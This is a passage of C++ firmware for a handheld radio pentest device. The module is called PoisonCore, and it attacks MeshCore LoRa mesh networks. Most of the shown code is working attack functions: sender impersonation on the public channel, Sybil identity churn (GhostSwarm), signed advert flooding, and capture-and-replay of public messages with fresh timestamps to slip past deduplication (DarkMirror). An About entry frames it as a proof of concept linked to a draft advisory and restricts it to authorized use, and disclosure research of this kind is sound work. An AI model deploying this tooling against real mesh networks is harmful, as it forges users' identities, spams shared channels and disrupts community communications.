      if (n == Nav::UP)   { if (sel > 0) sel--; redraw = true; }
      if (n == Nav::DOWN) { if (sel < total - 1) sel++; redraw = true; }
      if (n == Nav::SELECT) {
        if (sel < nodeCount_) { strncpy(sender, nodes_[sel].name, sizeof(sender) - 1); sender[sizeof(sender) - 1] = 0; picked = true; break; }
        char nm[20] = "";
        if (!textInput(ctx, "Spoof name:", nm, sizeof(nm)) || nm[0] == 0) { redraw = true; continue; }
        strncpy(sender, nm, sizeof(sender) - 1); sender[sizeof(sender) - 1] = 0; picked = true; break;
      }
      if (sel < top) top = sel; if (sel >= top + vis) top = sel - vis + 1;
      if (redraw) {
        redraw = false; Display& d = ctx.display; d.clear(color::Black);
        d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, "CoreImpersonator");
        for (int i = 0; i < vis; i++) {
          int idx = top + i; if (idx >= total) break;
          int y = lay::px(d, 15) + i * rowH;
          if (idx == sel) { d.fillRect(0, y, d.width(), rowH, theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::body(d)); }
          else d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
          char b[42];
          if (idx < nodeCount_) snprintf(b, sizeof(b), "%02X %s", nodes_[idx].prefix, nodes_[idx].name);
          else snprintf(b, sizeof(b), "[ type name manually ]");
          d.text(lay::px(d, 5), y + lay::px(d, 1), b);
        }
        d.flush();
      }
      delay(40);
    }
    if (!picked) { plora::end(); return; }
    char msg[100] = "";
    if (!textInput(ctx, "Message:", msg, sizeof(msg)) || msg[0] == 0) { plora::end(); return; }
    uint8_t buf[PC_MAX_MTU]; uint32_t ts = pc2::clock_now();
    int nn = pc2::build_group_text(pubchan_, sender, msg, ts, buf);
    if (nn > 0 && plora::tx(buf, nn) == 0) pcStatus(ctx, "sent");
    else pcStatus(ctx, "build error");
    plora::end();
  }

  // ---- GhostSwarm (auto: ephemeral identity churn, announce + messages) ----
  void runGhostSwarm(Context& ctx) {
    if (!radioUp(ctx)) { plora::end(); return; }
    ensurePub();
    static const char* GS[] = { "hola", "alguien por aca?", "probando", "buenas", "test", "qrv?", "ping", "aca andamos" };
    const uint8_t POOL = 8, ADV_N = 2, MSG_N = 2; const uint32_t ADV_GAP = 1500;
    Input* in = board().input; bool running = false;
    pc2::LocalIdentity id; char name[16] = "-"; uint8_t phase = 0, idx = 0;
    uint32_t next = 0, cycles = 0, advs = 0, msgs = 0; bool redraw = true;
    waitRelease(in);
    for (;;) {
      in->update();
      Nav n = in->next();
      if (n == Nav::BACK) { if (running) { running = false; redraw = true; } else break; }
      if (n == Nav::SELECT) {
        running = !running;
        if (running) { cycles = advs = msgs = 0; id.generate(); snprintf(name, sizeof(name), "Node-%02X%02X", (unsigned)(esp_random() & 0xFF), (unsigned)(esp_random() & 0xFF)); phase = 0; idx = 0; next = millis(); }
        redraw = true;
      }
      if (running && (int32_t)(millis() - next) >= 0) {
        uint8_t buf[PC_MAX_MTU]; int nn = 0; uint32_t ts = pc2::clock_now();
        if (phase == 0) {
          nn = pc2::build_advert(id, ADV_TYPE_CHAT, name, false, 0, 0, ts, buf);
          if (nn > 0 && plora::tx(buf, nn) == 0) advs++;
          idx++;
          if (idx < ADV_N) next = millis() + ADV_GAP;
          else { phase = 1; idx = 0; next = millis() + 5000 + (esp_random() % 15001); }
        } else {
          const char* m = GS[esp_random() % POOL];
          nn = pc2::build_group_text(pubchan_, name, m, ts, buf);
          if (nn > 0 && plora::tx(buf, nn) == 0) msgs++;
          idx++;
          if (idx < MSG_N) next = millis() + 5000 + (esp_random() % 15001);
          else { cycles++; id.generate(); snprintf(name, sizeof(name), "Node-%02X%02X", (unsigned)(esp_random() & 0xFF), (unsigned)(esp_random() & 0xFF)); phase = 0; idx = 0; next = millis(); }
        }
        redraw = true;
      }
      if (redraw) {
        redraw = false; Display& d = ctx.display; d.clear(color::Black);
        d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, "GhostSwarm");
        d.setText(running ? color::Red : theme().menuTextUnfoc, color::Black, lay::body(d));
        d.text(lay::px(d, 5), lay::px(d, 22), running ? "[ CHURN ACTIVE ]" : "[ stopped ]");
        d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
        char b[44]; snprintf(b, sizeof(b), "node: %s (%02X)", name, running ? id.pub[0] : 0); d.text(lay::px(d, 5), lay::px(d, 36), b);
        snprintf(b, sizeof(b), "phase: %s", phase == 0 ? "announce" : "messages"); d.text(lay::px(d, 5), lay::px(d, 50), b);
        snprintf(b, sizeof(b), "cycles:%lu adv:%lu msg:%lu", (unsigned long)cycles, (unsigned long)advs, (unsigned long)msgs); d.text(lay::px(d, 5), lay::px(d, 64), b);
        d.setText(0x5AEB, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 11), "ENTER on/off  ` back");
        d.flush();
      }
      delay(40);
    }
    plora::end();
  }

  // ---- DarkMirror (auto: capture Public GRP_TXT, replay with a live ts) ----
  void runDarkMirror(Context& ctx) {
    if (!ensureNodes() || !ensureDm() || !radioUp(ctx)) { plora::end(); return; }
    ensurePub();
    const uint32_t LISTEN = 30000, REPLAY = 30000, GAP = 5000;
    Input* in = board().input; bool running = false; uint8_t phase = 0;
    uint32_t phaseEnd = 0, nextTx = 0, replays = 0; int lastIdx = -1; bool redraw = true;
    waitRelease(in);
    for (;;) {
      uint32_t now = millis();
      in->update();
      Nav n = in->next();
      if (n == Nav::BACK) { if (running) { running = false; redraw = true; } else break; }
      if (n == Nav::SELECT) {
        running = !running;
        if (running) { phase = 0; phaseEnd = now + LISTEN; nextTx = 0; replays = 0; lastIdx = -1; plora::startRx(); }
        redraw = true;
      }
      if (running && phase == 0 && plora::available()) {
        uint8_t rb[PC_MAX_MTU]; int r = 0;
        int nn = plora::read(rb, sizeof(rb), &r);
        if (nn >= 2) { pc2::sniffer_process(nodes_, nodeCount_, rb, nn, r);
          pc2::DMMsg cap; if (pc2::dm_capture(pubchan_, rb, nn, cap)) { dmStore(cap.sender, cap.text); redraw = true; } }
      }
      if (running) {
        if (now >= phaseEnd) {
          if (phase == 0) { phase = 1; phaseEnd = now + REPLAY; nextTx = now; }
          else { phase = 0; phaseEnd = now + LISTEN; plora::startRx(); }
          redraw = true;
        }
        if (phase == 1 && now >= nextTx) {
          if (dmCount_ > 0) {
            int idx = (int)(esp_random() % (uint32_t)dmCount_);
            uint8_t buf[PC_MAX_MTU];
            int nn = pc2::build_group_text(pubchan_, dm_[idx].sender, dm_[idx].text, pc2::clock_now(), buf);
            if (nn > 0) { plora::tx(buf, nn); plora::startRx(); }
            lastIdx = idx; replays++;
          }
          nextTx = now + GAP; redraw = true;
        }
      }
      if (redraw) {
        redraw = false; Display& d = ctx.display; d.clear(color::Black);
        d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, "DarkMirror");
        d.setText(running ? color::Red : theme().menuTextUnfoc, color::Black, lay::body(d));
        d.text(lay::px(d, 5), lay::px(d, 22), running ? "[ MIRROR ACTIVE ]" : "[ stopped ]");
        d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
        char b[46]; snprintf(b, sizeof(b), "phase: %s", phase == 0 ? "listening" : "replay (live ts)"); d.text(lay::px(d, 5), lay::px(d, 36), b);
        snprintf(b, sizeof(b), "buffer:%d/%d  replays:%lu", dmCount_, DM_CAP, (unsigned long)replays); d.text(lay::px(d, 5), lay::px(d, 50), b);
        if (lastIdx >= 0 && lastIdx < dmCount_) snprintf(b, sizeof(b), "ult: %s: %.20s", dm_[lastIdx].sender, dm_[lastIdx].text);
        else snprintf(b, sizeof(b), "public channel only");
        { int mx = (d.width() - lay::px(d, 5)) / 6; if (mx >= 0 && (int)strlen(b) > mx) b[mx] = 0; }  // clip to width (no-op >=240)
        d.text(lay::px(d, 5), lay::px(d, 64), b);
        d.setText(0x5AEB, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 11), "ENTER on/off  ` back");
        d.flush();
      }
      delay(20);
    }
    plora::end();
  }

  bool startFlood(Context& ctx) {
    if (!configured_) { pcStatus(ctx, "Configure Config RF first"); run_ = R_NONE; return true; }
    if (!identity_.valid) identity_.generate();
    int8_t pwr = txPower_; if (pwr > PC_TX_POWER_MAX) pwr = PC_TX_POWER_MAX;
    if (!plora::begin(freqMHz_, bwKHz_, sf_, cr_, pc2::SYNC_WORD, pwr, 16, 1)) {
      showMsg(ctx, "SX1262 radio not detected"); return true;
    }
    plora::startRx();
    running_ = false; floodMode_ = 0; sent_ = 0; lastTx_ = 0; advTs_ = pc2::clock_now();
    run_ = R_FLOOD; drawFlood(ctx);
    return true;
  }

  void showMsg(Context& ctx, const char* m) {
    strncpy(msg_, m, sizeof(msg_) - 1); msg_[sizeof(msg_) - 1] = 0;
    run_ = R_MSG; drawCard(ctx, "PoisonCore", msg_, 0xFD20);
  }

  // ---- Announce Flood: Ed25519-signed advert spam ----
  Tick loopFlood(Context& ctx) {
    if (ctx.nav == Nav::BACK) { if (running_) { running_ = false; drawFlood(ctx); return Tick::CONTINUE; } return Tick::DONE; }
    if (ctx.nav == Nav::SELECT) { running_ = !running_; lastTx_ = 0; drawFlood(ctx); }
    if ((ctx.nav == Nav::LEFT || ctx.nav == Nav::RIGHT || ctx.nav == Nav::UP || ctx.nav == Nav::DOWN) && !running_) { floodMode_ ^= 1; drawFlood(ctx); }  // UP/DOWN too (rotary)
    const uint32_t RATE = 500;
    if (running_ && millis() - lastTx_ >= RATE) {
      lastTx_ = millis();
      uint8_t buf[PC_MAX_MTU]; int n = 0;
      if (floodMode_ == 0) {
        n = pc2::build_advert(identity_, ADV_TYPE_CHAT, "PoisonNode", false, 0, 0, advTs_++, buf);
      } else {
        sybil_.generate();
        char nm[16]; snprintf(nm, sizeof(nm), "Node-%02X%02X", (unsigned)(esp_random() & 0xFF), (unsigned)(esp_random() & 0xFF));
        n = pc2::build_advert(sybil_, ADV_TYPE_CHAT, nm, false, 0, 0, pc2::clock_now(), buf);
      }
      if (n > 0 && plora::tx(buf, n) == 0) sent_++;
      drawFlood(ctx);
    }
    return Tick::CONTINUE;
  }

  // ---- Config RF selector ----
  Tick loopConfig(Context& ctx) {
    static const float BW_SET[] = { 62.5f, 125.0f, 250.0f, 500.0f };
    switch (ctx.nav) {
      case Nav::BACK:   return Tick::DONE;
      case Nav::SELECT: configured_ = true; return Tick::DONE;
      case Nav::UP:     if (cfgRow_ > 0) cfgRow_--; drawConfig(ctx); break;
      case Nav::DOWN:   if (cfgRow_ < 5) cfgRow_++; drawConfig(ctx); break;
      case Nav::LEFT:
        applyDelta(-1, BW_SET); drawConfig(ctx); break;
      case Nav::RIGHT:
        applyDelta(+1, BW_SET); drawConfig(ctx); break;
      default: break;
    }
    // 'e' (in the stick PICKSET) cycles the focused field's value forward: the 2-button StickS3
    // has no LEFT/RIGHT to edit, and SELECT must stay "confirm" (Cardputer parity). Reachable via the key-picker.
    if (ctx.key == 'e' || ctx.key == 'E') { applyDelta(+1, BW_SET); drawConfig(ctx); }
    return Tick::CONTINUE;
  }

  void applyDelta(int dir, const float* BW_SET) {
    switch (cfgRow_) {
      case 0: {
        presetIdx_ = (presetIdx_ + (dir > 0 ? 1 : pc2::NUM_RF_PRESETS - 1)) % pc2::NUM_RF_PRESETS;
        freqMHz_ = pc2::RF_PRESETS[presetIdx_].freqMHz; bwKHz_ = pc2::RF_PRESETS[presetIdx_].bwKHz;
        sf_ = pc2::RF_PRESETS[presetIdx_].sf; cr_ = pc2::RF_PRESETS[presetIdx_].cr; break;
      }
      case 1: freqMHz_ += dir * 0.1f; if (freqMHz_ < 150) freqMHz_ = 150; if (freqMHz_ > 960) freqMHz_ = 960; break;
      case 2: { int cur = 0; for (int i = 0; i < 4; i++) if (BW_SET[i] == bwKHz_) cur = i;
                cur = (cur + (dir > 0 ? 1 : 3)) % 4; bwKHz_ = BW_SET[cur]; break; }
      case 3: sf_ = (uint8_t)constrain((int)sf_ + dir, 7, 12); break;
      case 4: cr_ = (uint8_t)constrain((int)cr_ + dir, 5, 8); break;
      case 5: txPower_ = (int8_t)constrain((int)txPower_ + dir, PC_TX_POWER_MIN, PC_TX_POWER_MAX); break;
    }
  }

  // ---- drawing ----
  void header(Display& d, const char* t) {
    d.clear(color::Black);
    d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, t);
  }
  void footer(Display& d, const char* s) {
    d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 12), s); d.flush();
  }

  void drawFlood(Context& ctx) {
    Display& d = ctx.display; header(d, "Announce Flood");
    char b[40];
    d.setText(running_ ? color::Red : theme().menuTextUnfoc, color::Black, lay::body(d));
    d.text(lay::px(d, 5), lay::px(d, 22), running_ ? "[ FLOOD ACTIVE ]" : "[ stopped ]");
    d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
    snprintf(b, sizeof(b), "Mode: %s", floodMode_ == 0 ? "Refresh" : "Sybil");
    d.text(lay::px(d, 5), lay::px(d, 36), b);
    snprintf(b, sizeof(b), "Sent: %lu", (unsigned long)sent_);
    d.text(lay::px(d, 5), lay::px(d, 50), b);
    footer(d, d.width() < 240 ? "ENT run ,/ mode BK bk" : "ENTER start/stop  , / mode  BKSP back");
  }

  void drawConfig(Context& ctx) {
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, "Config RF");
    static const char* L[] = { "Preset", "Freq", "BW", "SF", "CR", "TxPwr" };
    char v[40];
    for (int i = 0; i < 6; i++) {
      int y = lay::px(d, 14) + i * lay::px(d, 16);
      if (i == cfgRow_) { d.fillRect(0, y, d.width(), lay::px(d, 15), theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::body(d)); }
      else d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
      switch (i) {
        case 0: snprintf(v, sizeof(v), "%s < %s >", L[i], pc2::RF_PRESETS[presetIdx_].name); break;
        case 1: snprintf(v, sizeof(v), "%s < %.3f MHz >", L[i], freqMHz_); break;
        case 2: snprintf(v, sizeof(v), "%s < %.1f kHz >", L[i], bwKHz_); break;
        case 3: snprintf(v, sizeof(v), "%s < SF%u >", L[i], sf_); break;
        case 4: snprintf(v, sizeof(v), "%s < 4/%u >", L[i], cr_); break;
        default: snprintf(v, sizeof(v), "%s < %d dBm >", L[i], txPower_); break;
      }
      d.text(lay::px(d, 5), y, v);
    }
    d.setText(0x5AEB, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 23), d.width() < 240 ? ";. fld ,/ val ENT ok" : "; . field  , / value  ENTER apply");
    d.flush();
  }

  static constexpr int kCount = 9;
  static const poison::PEntry kEntries[kCount];
};

inline const poison::PEntry PoisonCoreModule::kEntries[PoisonCoreModule::kCount] = {
  { "Announce Flood",
    "Flood MeshCore adverts. Refresh mode (own identity, timestamp++) or Sybil mode (new identity per advert).", true },
  { "Channel / DM Spoof",
    "Post on the Public channel as any spoofed sender name, or DM a sniffed node. Abuses the unauthenticated GRP_TXT sender string.", true },
  { "CoreImpersonator",
    "Spoof a sender name on the Public channel (from a sniffed node or typed by hand).", true },
  { "GhostSwarm (auto)",
    "Churn of ephemeral identities: announce + a few channel messages, then regenerate and repeat.", true },
  { "DarkMirror (auto)",
    "Listen for Public channel GRP_TXT, then replay them with a live timestamp (skips MeshCore dedup).", true },
  { "Regen Identity",
    "Generate a fresh Ed25519 keypair + name (reset) for cost-free Sybil identities.", true },
  { "Recon / Sniffer",
    "Passive RX in real time: list every advert/node heard (prefix, type C/R/M, name, RSSI, age). Scroll with ;/. Receive only.", true },
  { "Config RF",
    "Preset / Freq / BW / SF / CR / TxPwr. Review and edit before any TX.", true },
  { "About PoisonCore",
    "MeshCore LoRa pentest PoC by Teno,\n"
    "sibling of PoisonMesh.\n"
    "HW: Cardputer ADV + Cap LoRa-1262\n"
    "(SX1262), sync word 0x12.\n"
    "GHSA draft: unauth sender identity\n"
    "+ weak replay (CWE-345/290/294).\n"
    "Authorized use only.", false },
};

}  // namespace evil
